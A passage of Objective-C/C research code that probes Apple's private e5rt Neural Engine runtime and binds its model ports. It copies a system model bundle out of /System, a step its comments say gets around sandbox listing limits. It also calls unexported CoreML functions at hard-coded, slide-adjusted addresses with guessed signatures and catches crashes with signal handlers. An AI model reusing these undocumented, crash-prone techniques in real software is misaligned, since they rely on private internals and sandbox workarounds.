        typedef int32_t (*l3_t)(void *, void *, void *);
        lib = NULL;
        rc = ((l3_t)sym[0])(&lib, best, NULL);
        sum_line("e5rt: libCreate3(&lib,path,NULL) rc=%#x lib=%p", rc, lib);
        if (rc || !lib) {
            lib = NULL;
            rc = ((l3_t)sym[0])(NULL, &lib, best);
            sum_line("e5rt: libCreate3(NULL,&lib,path) rc=%#x lib=%p", rc, lib);
        }
        if (rc || !lib) {
            lib = NULL;
            o1 = malloc(0x100); memset(o1, 0, 0x100);
            rc = ((l3_t)sym[0])(&lib, best, o1);
            sum_line("e5rt: libCreate3(&lib,path,opts) rc=%#x lib=%p", rc, lib);
            free(o1);
        }
    }
    if (!lib) {
        // copy the .bundle into writable Documents and retry - sandbox
        // may block cache writes for system paths
        NSString *srcBundle =
            @"/System/Library/ImagingNetworks/"
             "personsemantics-preview.H11.E5.espresso.bundle";
        NSString *dstBundle =
            [docdir2 stringByAppendingPathComponent:@"pv.H11.E5.espresso.bundle"];
        [[NSFileManager defaultManager] removeItemAtPath:dstBundle
                                               error:nil];
        NSError *cerr = nil;
        BOOL copied = [[NSFileManager defaultManager]
            copyItemAtPath:srcBundle toPath:dstBundle error:&cerr];
        sum_line("e5rt: copy bundle -> %d err=%s",
                 copied, cerr ? cerr.localizedDescription.UTF8String : "-");
        if (copied) {
            const char *tp = dstBundle.fileSystemRepresentation;
            lib = NULL; rc = -1;
            typedef int32_t (*lc_t)(void *, const char *);
            rc = ((lc_t)sym[0])(&lib, tp);
            sum_line("e5rt: libCreate(tmpBundle) rc=%#x lib=%p", rc, lib);
            if (rc == 0 && lib) goto have_lib;
            // also try the inner H11.bundle dir
            char tb[600];
            snprintf(tb, sizeof tb, "%s/H11.bundle", tp);
            lib = NULL;
            rc = ((lc_t)sym[0])(&lib, tb);
            sum_line("e5rt: libCreate(tmpH11.bundle) rc=%#x lib=%p", rc, lib);
        }
    }
    if (!lib) goto out;
have_lib:;
    // dump E5 bundle contents - metadata may hold tensor shapes/sizes.
    // sandbox blocks readdir on /System - copy bundle to Documents first
    // (copyItemAtPath proved working), then enumerate the copy.
    {
        NSString *bd = @"/System/Library/ImagingNetworks/"
                        "personsemantics-preview.H11.E5.espresso.bundle";
        NSFileManager *fm = [NSFileManager defaultManager];
        NSString *dd = [docdir2 stringByAppendingPathComponent:@"e5dump"];
        [fm removeItemAtPath:dd error:nil];
        [fm createDirectoryAtPath:dd withIntermediateDirectories:YES
                       attributes:nil error:nil];
        NSString *cbundle = [dd stringByAppendingPathComponent:@"pv.bundle"];
        [fm removeItemAtPath:cbundle error:nil];
        NSError *ce = nil;
        BOOL ok = [fm copyItemAtPath:bd toPath:cbundle error:&ce];
        sum_line("e5rt: bundle copy -> %d err=%s", ok,
                 ce ? ce.localizedDescription.UTF8String : "-");
        // also copy inner files individually (non-recursive fallback)
        const char *inner[] = {
            "/H11.bundle", "/H11.bundle/H11.e5",
            "/H11.bundle/main", "/H11.bundle/main/segment_0__ane",
            "/H11.bundle/main/segment_0__ane/net.hwx", NULL };
        for (int i = 0; inner[i]; i++) {
            NSString *sp = [bd stringByAppendingPathComponent:
                            [NSString stringWithUTF8String:
                             inner[i] + 1]];
            NSString *dp = [dd stringByAppendingPathComponent:
                            [NSString stringWithUTF8String:
                             inner[i] + 1]];
            [[NSFileManager defaultManager]
                createDirectoryAtPath:dp.stringByDeletingLastPathComponent
      withIntermediateDirectories:YES attributes:nil error:nil];
            if ([fm copyItemAtPath:sp toPath:dp error:nil])
                sum_line("e5rt: copied %s", inner[i]);
        }
        NSDirectoryEnumerator *en = ok ?
            [fm enumeratorAtPath:cbundle] : nil;
        NSString *f; int cnt = 0;
        while (en && (f = [en nextObject]) && cnt < 400) {
            NSString *fp = [cbundle stringByAppendingPathComponent:f];
            NSDictionary *fa = [fm attributesOfItemAtPath:fp error:nil];
            unsigned long long fsz = [fa fileSize];
            sum_line("e5rt: efile %s size=%llu", f.UTF8String, fsz);
            if (fsz && fsz < 2097152 && cnt < 80) {
                NSString *dst = [dd stringByAppendingPathComponent:
                    [@"c_" stringByAppendingString:
                     [f stringByReplacingOccurrencesOfString:@"/"
                                             withString:@"_"]]];
                if ([fm copyItemAtPath:fp toPath:dst error:nil])
                    sum_line("e5rt:   copied -> %s",
                             dst.lastPathComponent.UTF8String);
            }
            cnt++;
        }
    }
    // num functions (uint64_t out per ANEForge e5rt_api.h)
    uint64_t nfun64 = 0;
    typedef int32_t (*gn_t)(void *, uint64_t *);
    rc = ((gn_t)sym[1])(lib, &nfun64);
    nfun = (uint32_t)nfun64;
    sum_line("e5rt: numFunctions rc=%#x n=%u", rc, nfun);
    if (!nfun) goto out;
    // retain "main" (idx0 failed before; name works)
    typedef int32_t (*rfn_t)(void *, const char *, void *);
    rc = ((rfn_t)sym[3])(lib, "main", &func);
    sum_line("e5rt: retainFunc(main) rc=%#x func=%p", rc, func);
    if (rc != 0 || !func) goto out;
    // load_for_execution is deprecated upstream (rc=2 expected) - skip it.
    // FULL DISPATCH (ANEForge recipe): op_options -> operation -> ports ->
    // buffers -> stream -> execute_sync. This is what actually loads the
    // program into the ANE execution context.
    {
        const char *ps[] = {
            "e5rt_precompiled_compute_op_create_options_create_with_program_function",
            "e5rt_precompiled_compute_op_create_options_set_operation_name",
            "e5rt_precompiled_compute_op_create_options_set_allocate_intermediate_buffers",
            "e5rt_execution_stream_operation_create_precompiled_compute_operation_with_options",
            "e5rt_execution_stream_operation_retain_input_port",
            "e5rt_execution_stream_operation_retain_output_port",
            "e5rt_execution_stream_operation_prepare_op_for_encode",
            "e5rt_execution_stream_create",
            "e5rt_execution_stream_encode_operation",
            "e5rt_execution_stream_execute_sync",
            "e5rt_buffer_object_alloc",
            "e5rt_buffer_object_get_data_ptr",
            "e5rt_io_port_bind_buffer_object",
            "e5rt_program_function_get_num_extern_inputs",
            "e5rt_program_function_get_num_extern_outputs",
            "e5rt_program_function_get_extern_input_names",
            "e5rt_program_function_get_extern_output_names",
            "e5rt_execution_stream_operation_retain_inout_port",
            "e5rt_buffer_object_get_size",
            "e5rt_io_port_get_size",
            "e5rt_io_port_get_name",
            "e5rt_io_port_get_tensor_desc",
            "e5rt_tensor_desc_get_size",
            "e5rt_tensor_desc_get_shape",
            "e5rt_program_function_get_extern_input_sizes",
            "e5rt_program_function_get_extern_output_sizes",
            "e5rt_program_function_get_extern_inputs",
            "e5rt_program_function_get_extern_outputs",
            "e5rt_execution_stream_operation_get_num_input_ports",
            "e5rt_execution_stream_operation_get_num_output_ports",
            "e5rt_io_port_bind_surface_object",
            "e5rt_surface_object_create",
            NULL };
        for (int i = 0; ps[i] && n2 < 40; i++) {
            s2[n2] = dlsym(esp, ps[i]);
            sum_line("e5rt:   %-62s -> %p", ps[i], s2[n2]);
            n2++;
        }
        // extra candidates: surface/iosurface binds + indexed port getters
        static const char *xs[] = {
            "e5rt_execution_stream_operation_get_input_port",
            "e5rt_execution_stream_operation_get_output_port",
            "e5rt_execution_stream_operation_get_extern_input_port",
            "e5rt_execution_stream_operation_get_extern_output_port",
            "e5rt_surface_object_alloc",
            "e5rt_surface_object_create_with_iosurface",
            "e5rt_surface_object_create_with_surface",
            "e5rt_io_port_bind_iosurface",
            "e5rt_io_port_bind_surface",
            "e5rt_execution_stream_operation_bind_input_port",
            "e5rt_program_function_get_extern_input_port_names",
            "e5rt_program_function_get_extern_output_port_names",
            "e5rt_buffer_object_create_with_iosurface",
            "e5rt_buffer_object_create",
            "e5rt_surface_desc_create",
            "e5rt_surface_desc_get_width",
            "e5rt_surface_desc_get_height",
            "e5rt_surface_desc_get_pixel_format",
            "e5rt_io_port_get_surface_desc",
            "e5rt_io_port_copy_tensor_desc",
            "e5rt_program_function_get_extern_input",
            "e5rt_program_function_get_extern_output",
            "e5rt_execution_stream_operation_retain_port",
            "e5rt_tensor_desc_create",
            "e5rt_tensor_desc_get_data_type",
            "e5rt_tensor_desc_get_num_dimensions",
            NULL };
        for (int i = 0; xs[i]; i++) {
            void *x = dlsym(esp, xs[i]);
            sum_line("e5rt:   x %-60s -> %p", xs[i], x);
        }
    }
    // extern port counts: guess (func, &count)
    if (s2[13]) {
        typedef int32_t (*ec_t)(void *, uint64_t *);
        rc = ((ec_t)s2[13])(func, &nin);
        sum_line("e5rt: numExternInputs rc=%#x n=%llu", rc,
                 (unsigned long long)nin);
        rc = ((ec_t)s2[14])(func, &nout);
        sum_line("e5rt: numExternOutputs rc=%#x n=%llu", rc,
                 (unsigned long long)nout);
    }
    // op options -> operation
    if (s2[0] && s2[3]) {
        typedef int32_t (*oc_t)(void *, void *);
        typedef int32_t (*sn_t)(void *, const char *);
        typedef int32_t (*ab_t)(void *, int);
        rc = ((oc_t)s2[0])(&op_opts, func);
        sum_line("e5rt: opOptionsCreate rc=%#x opts=%p", rc, op_opts);
        if (rc == 0 && op_opts) {
            if (s2[1]) { rc = ((sn_t)s2[1])(op_opts, "main");
                sum_line("e5rt: setOpName rc=%#x", rc); }
            if (s2[2]) { rc = ((ab_t)s2[2])(op_opts, 1);
                sum_line("e5rt: setAllocInterm rc=%#x", rc); }
            rc = ((oc_t)s2[3])(&op, op_opts);
            sum_line("e5rt: opCreate rc=%#x op=%p", rc, op);
        }
    }
    if (op && s2[4] && s2[5]) {
        // REAL port names via get_extern_*_names (func, count, char**)
        const char *inm[8] = {0}, *onm[8] = {0};
        if (s2[15] && nin) {
            typedef int32_t (*en_t)(void *, uint64_t, const char **);
            rc = ((en_t)s2[15])(func, nin, inm);
            sum_line("e5rt: externInNames rc=%#x n0=%s n1=%s", rc,
                     inm[0]?inm[0]:"-", inm[1]?inm[1]:"-");
        }
        if (s2[16] && nout) {
            typedef int32_t (*en_t)(void *, uint64_t, const char **);
            rc = ((en_t)s2[16])(func, nout, onm);
            sum_line("e5rt: externOutNames rc=%#x n0=%s n1=%s", rc,
                     onm[0]?onm[0]:"-", onm[1]?onm[1]:"-");
        }
        // retain ports by discovered names (fallback: guesses)
        typedef int32_t (*rp_t)(void *, const char *, void **);
        int ih = 0, oh = 0;
        if (inm[0]) { rc = ((rp_t)s2[4])(op, inm[0], &inport[0]);
            if (rc == 0 && inport[0]) { ih = 1;
                sum_line("e5rt: *** input port '%s' = %p", inm[0], inport[0]); } }
        for (int i = 0; i < (int)nout && i < 8; i++) {
            if (!onm[i]) continue;
            void *p = NULL;
            rc = ((rp_t)s2[5])(op, onm[i], &p);
            if (rc == 0 && p) { outport[oh++] = p;
                sum_line("e5rt: *** output port '%s' = %p", onm[i], p); }
        }
        if (!ih) { // fallback guesses
            static const char *pn[] = {
                "image__Placeholder__0","input","input0","x","data", NULL };
            for (int i = 0; pn[i]; i++) {
                void *p = NULL;
                rc = ((rp_t)s2[4])(op, pn[i], &p);
                if (rc == 0 && p) { inport[ih++] = p;
                    sum_line("e5rt: *** input port '%s' = %p", pn[i], p); break; }
            }
        }
        if (!oh) {
            static const char *pn[] = {
                "output","output0","output1","result","y", NULL };
            for (int i = 0; pn[i] && oh < 8; i++) {
                void *p = NULL;
                rc = ((rp_t)s2[5])(op, pn[i], &p);
                if (rc == 0 && p) { outport[oh++] = p;
                    sum_line("e5rt: *** output port '%s' = %p", pn[i], p); }
            }
        }
        sum_line("e5rt: ports found in=%d out=%d", ih, oh);
        // hex-dump object headers - vtable ptrs enable offline analysis
        {
            void *dobjs[5] = { inport[0], outport[0], outport[1], func, op };
            const char *dnm[5] = { "inport", "outport0", "outport1",
                                   "func", "op" };
            for (int k = 0; k < 5; k++) {
                if (!dobjs[k]) continue;
                char hx[400]; int ho = 0;
                uint8_t *bp = (uint8_t *)dobjs[k];
                for (int j = 0; j < 0x60 && ho < 390; j++)
                    ho += snprintf(hx + ho, sizeof(hx) - ho, "%02x", bp[j]);
                sum_line("e5rt: objdump %s @%p = %s", dnm[k], dobjs[k], hx);
            }
        }
        // probe size/name getters on the retained ports
        if (ih) {
            void *pp[3] = { inport[0], outport[0], outport[1] };
            const char *pnm[3] = { "in0", "out0", "out1" };
            int gi[] = {19};
            for (int g = 0; g < 1; g++) {
                if (!s2[gi[g]]) continue;
                for (int k = 0; k < 3; k++) {
                    if (!pp[k]) continue;
                    uint64_t v = 0;
                    typedef int32_t (*g_t)(void *, uint64_t *);
                    rc = ((g_t)s2[gi[g]])(pp[k], &v);
                    if (rc == 0)
                        sum_line("e5rt: s2[%d] on %s rc=0 val=%llu",
                                 gi[g], pnm[k], (unsigned long long)v);
                }
            }
        }
        // --- MLE5 port introspection via CoreML LOCAL syms ---
        // MLE5* live in CoreML.framework as LOCAL symbols (not exported ->
        // dlsym always NULL). Call by computed address: unslid addr + slide.
        // Unslid addrs from dyld cache; device bytes verified identical.
        uintptr_t cbase = 0;
        for (uint32_t ii = 0; ii < _dyld_image_count(); ii++) {
            const char *in = _dyld_get_image_name(ii);
            if (in && strstr(in, "CoreML.framework/CoreML")) {
                cbase = (uintptr_t)_dyld_get_image_header(ii); break;
            }
        }
        int64_t cslide = cbase ? (int64_t)(cbase - 0x19ef39000ULL) : 0;
        void *sup = cslide ? (void *)(0x19f356484ULL + cslide) : NULL;
        void *tdf = cslide ? (void *)(0x19f352ffcULL + cslide) : NULL;
        void *sdf = cslide ? (void *)(0x19f35489cULL + cslide) : NULL;
        void *bbf = cslide ? (void *)(0x19f356344ULL + cslide) : NULL;
        void *dtf = cslide ? (void *)(0x19f356214ULL + cslide) : NULL;
        sum_line("e5rt: CoreML base=%#lx slide=%#lx sup=%p tdf=%p sdf=%p bbf=%p dtf=%p",
                 (unsigned long)cbase, (long)cslide, sup, tdf, sdf, bbf, dtf);
        if (tdf) {
            uint32_t probe = *(volatile uint32_t *)tdf;
            sum_line("e5rt: tdf.head=%#x (want d503237f)", probe);
        }
        // e5rt extras not yet dlsym'd
        void *e_is_surf = dlsym(esp, "e5rt_io_port_is_surface");
        void *e_ta_bo  = dlsym(esp, "e5rt_tensor_desc_alloc_buffer_object");
        void *e_elmsg  = dlsym(esp, "e5rt_get_last_error_message");
        void *e_tnume  = dlsym(esp, "e5rt_tensor_desc_get_num_elements");
        void *e_trank  = dlsym(esp, "e5rt_tensor_desc_get_rank");
        void *e_soi    = dlsym(esp, "e5rt_surface_object_create_from_iosurface");
        void *e_csoi   = dlsym(esp, "e5rt_create_surface_object_from_iosurface");
        void *e_sdcr   = dlsym(esp, "e5rt_surface_desc_create");
        void *e_sdw    = dlsym(esp, "e5rt_surface_desc_get_width");
        void *e_sdh    = dlsym(esp, "e5rt_surface_desc_get_height");
        void *e_sdfmt  = dlsym(esp, "e5rt_surface_desc_get_format");
        void *e_pon    = dlsym(esp, "e5rt_io_port_get_name");
        sum_line("e5rt: x is_surf=%p ta_bo=%p elmsg=%p tnume=%p trank=%p soi=%p csoi=%p sdcr=%p sdw=%p sdh=%p sdfmt=%p pon=%p",
                 e_is_surf, e_ta_bo, e_elmsg, e_tnume, e_trank, e_soi, e_csoi,
                 e_sdcr, e_sdw, e_sdh, e_sdfmt, e_pon);
        // error-string probe helper (TLS getter; try char* and std::string*)
        #define E5_LASTERR() ({ \
            const char *es_ = "?"; \
            if (e_elmsg) { \
                const char *(*f_)(void) = (const char *(*)(void))e_elmsg; \
                uintptr_t r_ = (uintptr_t)f_(); \
                if (r_ > 0x10000 && r_ < 0x8000000000ULL) { \
                    volatile char c0_ = *(volatile char *)r_; \
                    if (c0_ >= 0x20 && c0_ < 0x7f) es_ = (const char *)r_; \
                    else { \
                        uintptr_t q_ = *(volatile uintptr_t *)r_; \
                        if (q_ > 0x10000 && q_ < 0x8000000000ULL) { \
                            volatile char c1_ = *(volatile char *)q_; \
                            if (c1_ >= 0x20 && c1_ < 0x7f) es_ = (const char *)q_; \
                        } \
                    } \
                } \
            } es_; })
        {
            void *pp[3] = { inport[0], outport[0], outport[1] };
            const char *pnm[3] = { "in0", "out0", "out1" };
            // MLE5 helpers raise NSException (->SIGABRT) on error - guard all
            struct sigaction nsa_i, osa_i[6]; int nsig_i = 0;
            memset(&nsa_i, 0, sizeof nsa_i);
            nsa_i.sa_handler = e5_jmp_handler;
            sigemptyset(&nsa_i.sa_mask);
            { int sg[6] = {SIGSEGV,SIGBUS,SIGABRT,SIGILL,SIGTRAP,SIGFPE};
              for (int s = 0; s < 6; s++)
                  sigaction(sg[s], &nsa_i, &osa_i[s]); nsig_i = 6; }
            for (int k = 0; k < 3; k++) {
                void *pt = pp[k]; if (!pt) continue;
                if (sigsetjmp(g_e5jb, 1) != 0) {
                    sum_line("e5rt: %s introspect CRASH caught", pnm[k]);
                    continue;
                }
                if (e_pon) {
                    typedef int32_t (*nm_t)(void *, const char **);
                    const char *pn_ = NULL;
                    int32_t nrc = ((nm_t)e_pon)(pt, &pn_);
                    sum_line("e5rt: %s portname rc=%#x name=%s", pnm[k], nrc,
                             pn_ ? pn_ : "-");
                }
                if (e_is_surf) {
                    int ib = -1;
                    typedef int32_t (*is_t)(void *, int *);
                    int32_t irc = ((is_t)e_is_surf)(pt, &ib);
                    sum_line("e5rt: %s is_surface rc=%#x val=%d", pnm[k], irc, ib);
                }
                if (sup) {
                    @try {
                        typedef int (*sb_t)(void *, int);
                        char sb[80]; int so = 0;
                        for (int t = 0; t < 4; t++) {
                            int v = ((sb_t)sup)(pt, t);
                            so += snprintf(sb + so, sizeof(sb) - so, " t%d=%d", t, v);
                        }
                        sum_line("e5rt: %s supports%s", pnm[k], sb);
                    } @catch (id ex) {
                        sum_line("e5rt: %s supports threw", pnm[k]);
                    }
                }
                // direct supported-types query - pure e5rt, no ObjC raise
                {
                    void *e_sbt0 = dlsym(esp,
                        "e5rt_io_port_get_supported_buffer_types");
                    if (e_sbt0) {
                        uint64_t cnt = 0; uint32_t *arr = NULL;
                        typedef int32_t (*sbt_t)(void *, uint64_t *, uint32_t **);
                        int32_t xrc = ((sbt_t)e_sbt0)(pt, &cnt, &arr);
                        char tb[160]; int to = 0; tb[0] = 0;
                        if (xrc == 0 && arr)
                            for (uint64_t q = 0; q < cnt && q < 10 && to < 140; q++)
                                to += snprintf(tb + to, sizeof(tb) - to,
                                               " %u", arr[q]);
                        sum_line("e5rt: %s supTypes rc=%#x cnt=%llu:%s",
                                 pnm[k], xrc, (unsigned long long)cnt, tb);
                    }
                }
                if (tdf) {
                    void *d = NULL;
                    typedef int32_t (*td_t)(void **, void *);
                    int32_t trc = ((td_t)tdf)(&d, pt);
                    sum_line("e5rt: %s tdesc rc=%#x td=%p err=%s",
                             pnm[k], trc, d, E5_LASTERR());
                    if (trc == 0 && d) {
                        char hx[200]; int ho = 0;
                        uint8_t *bp = (uint8_t *)d;
                        for (int j = 0; j < 0x50 && ho < 190; j++)
                            ho += snprintf(hx + ho, sizeof(hx) - ho, "%02x", bp[j]);
                        sum_line("e5rt: %s tdesc.raw=%s", pnm[k], hx);
                        if (s2[22]) {
                            typedef int32_t (*tsz_t)(void *, uint64_t *);
                            uint64_t tv = 0;
                            int32_t xrc = ((tsz_t)s2[22])(d, &tv);
                            sum_line("e5rt: %s tdesc.get_size rc=%#x v=%llu err=%s",
                                     pnm[k], xrc, (unsigned long long)tv, E5_LASTERR());
                        }
                        if (e_tnume) {
                            uint64_t ne = 0;
                            typedef int32_t (*tn_t)(void *, uint64_t *);
                            int32_t xrc = ((tn_t)e_tnume)(d, &ne);
                            sum_line("e5rt: %s tdesc.numel rc=%#x v=%llu",
                                     pnm[k], xrc, (unsigned long long)ne);
                        }
                        if (e_trank) {
                            uint64_t rk = 0;
                            typedef int32_t (*tr_t)(void *, uint64_t *);
                            int32_t xrc = ((tr_t)e_trank)(d, &rk);
                            sum_line("e5rt: %s tdesc.rank rc=%#x v=%llu",
                                     pnm[k], xrc, (unsigned long long)rk);
                        }
                        if (dtf) {
                            void *dt = NULL;
                            typedef int32_t (*dt_t)(void **, void *);
                            int32_t xrc = ((dt_t)dtf)(&dt, d);
                            sum_line("e5rt: %s tdesc.dtype rc=%#x dt=%p",
                                     pnm[k], xrc, dt);
                            if (dt) {
                                char hx2[160]; int ho2 = 0;
                                uint8_t *bp2 = (uint8_t *)dt;
                                for (int j = 0; j < 0x40 && ho2 < 150; j++)
                                    ho2 += snprintf(hx2 + ho2, sizeof(hx2) - ho2, "%02x", bp2[j]);
                                sum_line("e5rt: %s dtype.raw=%s", pnm[k], hx2);
                            }
                        }
                        // tensor_desc_alloc_buffer_object: 4-arg, try permutations
                        if (e_ta_bo) {
                            struct sigaction nsa2, osa3, osa4;
                            memset(&nsa2, 0, sizeof nsa2);
                            nsa2.sa_handler = e5_jmp_handler;
                            sigemptyset(&nsa2.sa_mask);
                            sigaction(SIGSEGV, &nsa2, &osa3);
                            sigaction(SIGBUS, &nsa2, &osa4);
                            void *tb2 = NULL;
                            if (sigsetjmp(g_e5jb, 1) == 0) {
                            typedef int32_t (*ta4_t)(void *, void *, uint64_t, void *);
                            int32_t arc = ((ta4_t)e_ta_bo)(&tb2, d, 0, NULL);
                            sum_line("e5rt: %s ta_bo(&b,d,0,NULL) rc=%#x b=%p err=%s",
                                     pnm[k], arc, tb2, E5_LASTERR());
                            if (arc != 0 || !tb2) {
                                tb2 = NULL;
                                arc = ((ta4_t)e_ta_bo)(d, &tb2, 0, NULL);
                                sum_line("e5rt: %s ta_bo(d,&b,0,NULL) rc=%#x b=%p",
                                         pnm[k], arc, tb2);
                            }
                            if (arc == 0 && tb2) {
                                int32_t brc = ((int32_t (*)(void *, void *))s2[12])(pt, tb2);
                                sum_line("e5rt: %s ta_bo bind rc=%#x", pnm[k], brc);
                            }
                            } else {
                                sum_line("e5rt: %s ta_bo CRASH caught", pnm[k]);
                            }
                            sigaction(SIGSEGV, &osa3, NULL);
                            sigaction(SIGBUS, &osa4, NULL);
                        }
                    }
                }
                if (sdf) {
                    void *d = NULL;
                    typedef int32_t (*sd_t)(void **, void *);
                    int32_t src = ((sd_t)sdf)(&d, pt);
                    sum_line("e5rt: %s sdesc rc=%#x sd=%p", pnm[k], src, d);
                    if (src == 0 && d) {
                        char hx[200]; int ho = 0;
                        uint8_t *bp = (uint8_t *)d;
                        for (int j = 0; j < 0x50 && ho < 190; j++)
                            ho += snprintf(hx + ho, sizeof(hx) - ho, "%02x", bp[j]);
                        sum_line("e5rt: %s sdesc.raw=%s", pnm[k], hx);
                        if (e_sdw) {
                            uint64_t w = 0;
                            typedef int32_t (*sw_t)(void *, uint64_t *);
                            int32_t xrc = ((sw_t)e_sdw)(d, &w);
                            sum_line("e5rt: %s sdesc.w rc=%#x v=%llu", pnm[k], xrc,
                                     (unsigned long long)w);
                        }
                        if (e_sdh) {
                            uint64_t h = 0;
                            typedef int32_t (*sh_t)(void *, uint64_t *);
                            int32_t xrc = ((sh_t)e_sdh)(d, &h);
                            sum_line("e5rt: %s sdesc.h rc=%#x v=%llu", pnm[k], xrc,
                                     (unsigned long long)h);
                        }
                        if (e_sdfmt) {
                            uint64_t f = 0;
                            typedef int32_t (*sf_t)(void *, uint64_t *);
                            int32_t xrc = ((sf_t)e_sdfmt)(d, &f);
                            sum_line("e5rt: %s sdesc.fmt rc=%#x v=%llu", pnm[k], xrc,
                                     (unsigned long long)f);
                        }
                    }
                }
                if (bbf) {
                    void *b = NULL;
                    typedef int32_t (*bb_t)(void **, void *);
                    int32_t brc = ((bb_t)bbf)(&b, pt);
                    sum_line("e5rt: %s boundBuf rc=%#x b=%p", pnm[k], brc, b);
                }
            }
            { int sg[6] = {SIGSEGV,SIGBUS,SIGABRT,SIGILL,SIGTRAP,SIGFPE};
              for (int s = 0; s < 6; s++) sigaction(sg[s], &osa_i[s], NULL); }
        }
        // ===== CANONICAL BIND (signatures reversed from CoreML MLE5*) =====
        // CoreML recipe (MLE5BindEmptyMemoryObjectToPort):
        //   tensor : tdesc -> e5rt_tensor_desc_alloc_buffer_object(td,0,1,&buf)
        //            -> e5rt_io_port_bind_buffer_object(port,buf)
        //   surf   : sdesc -> e5rt_surface_object_alloc(&so,sd,0)
        //            -> e5rt_io_port_bind_surface_object(port,so)
        //   iosurf : e5rt_surface/buffer_object_create_from_iosurface(&o,ios)
        //   query  : e5rt_io_port_get_supported_buffer_types(port,&cnt,&arr)
        int bin_b[8] = {0}, bout_b[8] = {0};
        void *cib[8] = {0}, *cob[8] = {0};
        {
            void *e_sbt  = dlsym(esp, "e5rt_io_port_get_supported_buffer_types");
            void *e_rtd  = dlsym(esp, "e5rt_io_port_retain_tensor_desc");
            void *e_rsd  = dlsym(esp, "e5rt_io_port_retain_surface_desc");
            void *e_sa   = dlsym(esp, "e5rt_surface_object_alloc");
            void *e_bo_ty= dlsym(esp, "e5rt_buffer_object_get_type");
            void *e_bo_sz= s2[18];
            void *trait_f = cslide ? (void *)(0x19f352730ULL + cslide) : NULL;
            void *gsh_f   = cslide ? (void *)(0x19f35312cULL + cslide) : NULL;
            void *gws_f   = cslide ? (void *)(0x19f3538bcULL + cslide) : NULL;
            void *ghs_f   = cslide ? (void *)(0x19f3539d4ULL + cslide) : NULL;
            void *nbu_f   = cslide ? (void *)(0x19f354774ULL + cslide) : NULL;
            void *nsu_f   = cslide ? (void *)(0x19f3549ccULL + cslide) : NULL;
            sum_line("e5rt: canon sbt=%p rtd=%p rsd=%p sa=%p bo_ty=%p bo_sz=%p "
                     "trait=%p gsh=%p gws=%p ghs=%p nbu=%p nsu=%p",
                     e_sbt, e_rtd, e_rsd, e_sa, e_bo_ty, e_bo_sz,
                     trait_f, gsh_f, gws_f, ghs_f, nbu_f, nsu_f);
            void *ports_all[16]; const char *pnam[16]; int np_all = 0;
            for (int i = 0; i < ih && i < 8; i++) {
                ports_all[np_all] = inport[i]; pnam[np_all] = "in"; np_all++; }
            for (int i = 0; i < oh && i < 8; i++) {
                ports_all[np_all] = outport[i]; pnam[np_all] = "out"; np_all++; }
            struct sigaction nsa_c, osa_c[6];
            memset(&nsa_c, 0, sizeof nsa_c);
            nsa_c.sa_handler = e5_jmp_handler;
            sigemptyset(&nsa_c.sa_mask);
            { int sg[6] = {SIGSEGV,SIGBUS,SIGABRT,SIGILL,SIGTRAP,SIGFPE};
              for (int s = 0; s < 6; s++) sigaction(sg[s], &nsa_c, &osa_c[s]); }
            for (int pi = 0; pi < np_all; pi++) {
                void *pt = ports_all[pi]; if (!pt) continue;
                if (sigsetjmp(g_e5jb, 1) != 0) {
                    sum_line("e5rt: canon %s%d CRASH caught", pnam[pi], pi);
                    continue;
                }
                if (e_sbt) {
                    uint64_t cnt = 0; uint32_t *arr = NULL;
                    typedef int32_t (*sbt_t)(void *, uint64_t *, uint32_t **);
                    int32_t xrc = ((sbt_t)e_sbt)(pt, &cnt, &arr);
                    char tb[160]; int to = 0; tb[0] = 0;
                    if (xrc == 0 && arr)
                        for (uint64_t q = 0; q < cnt && q < 10 && to < 140; q++)
                            to += snprintf(tb + to, sizeof(tb) - to, " %u", arr[q]);
                    sum_line("e5rt: canon %s%d supTypes rc=%#x cnt=%llu:%s",
                             pnam[pi], pi, xrc, (unsigned long long)cnt, tb);
                }
                int tr = -1;
                if (trait_f) {
                    typedef int (*trt_t)(void *);
                    tr = ((trt_t)trait_f)(pt);
                }
                sum_line("e5rt: canon %s%d trait=%d", pnam[pi], pi, tr);
                int do_tensor = (tr == 1 || tr < 0);
                int do_surf   = (tr != 1);
                // ---- tensor path (own crash guard) ----
                if (do_tensor && sigsetjmp(g_e5jb, 1) == 0) {
                void *td = NULL;
                if (tdf) ((int32_t (*)(void **, void *))tdf)(&td, pt);
                if ((!td || td == (void *)-1) && e_rtd) {
                    td = NULL;
                    typedef int32_t (*rtd_t)(void *, void **);
                    int32_t xrc = ((rtd_t)e_rtd)(pt, &td);
                    if (xrc != 0 || !td) {
                        td = NULL;
                        typedef int32_t (*rtd2_t)(void **, void *);
                        ((rtd2_t)e_rtd)(&td, pt);
                    }
                }
                if (td) {
                    if (gsh_f) {
                        uint64_t dcnt = 0;
                        typedef uint64_t *(*gsh_t)(void *, uint64_t *);
                        uint64_t *dims = ((gsh_t)gsh_f)(td, &dcnt);
                        char dh[128]; int dho = 0; dh[0] = 0;
                        if (dims)
                            for (uint64_t q = 0; q < dcnt && q < 8 && dho < 120; q++)
                                dho += snprintf(dh + dho, sizeof(dh) - dho,
                                                "%s%llu", q ? "x" : "",
                                                (unsigned long long)dims[q]);
                        sum_line("e5rt: canon %s%d tdesc=%p shape[%llu]=%s",
                                 pnam[pi], pi, td, (unsigned long long)dcnt, dh);
                    }
                    // canonical: alloc_buffer_object(td, u32, u64, &buf)
                    void *tb = NULL; int32_t arc = -1;
                    typedef int32_t (*ta_t)(void *, uint32_t, uint64_t, void **);
                    static const uint32_t aa[] = {0,1,2,3};
                    static const uint64_t bb[] = {0,1,2};
                    for (int ai = 0; ai < 4 && !tb; ai++)
                        for (int bi = 0; bi < 3 && !tb; bi++) {
                            tb = NULL;
                            arc = ((ta_t)e_ta_bo)(td, aa[ai], bb[bi], &tb);
                            if (arc == 0 && tb) {
                                sum_line("e5rt: canon %s%d ta_bo(td,%u,%llu) OK buf=%p",
                                         pnam[pi], pi, aa[ai],
                                         (unsigned long long)bb[bi], tb);
                                break;
                            }
                        }
                    if (!tb) {
                        // also try CoreML's exact (td,0,1) then reversed-out forms
                        tb = NULL;
                        arc = ((ta_t)e_ta_bo)(td, 0, 1, &tb);
                        sum_line("e5rt: canon %s%d ta_bo exact rc=%#x buf=%p",
                                 pnam[pi], pi, arc, tb);
                    }
                    if (tb) {
                        typedef int32_t (*bb_t)(void *, void *);
                        int32_t brc = ((bb_t)s2[12])(pt, tb);
                        sum_line("e5rt: canon %s%d bindBuffer rc=%#x",
                                 pnam[pi], pi, brc);
                        if (brc == 0) {
                            if (pnam[pi][0] == 'i') { bin_b[pi] = 1; cib[pi] = tb; }
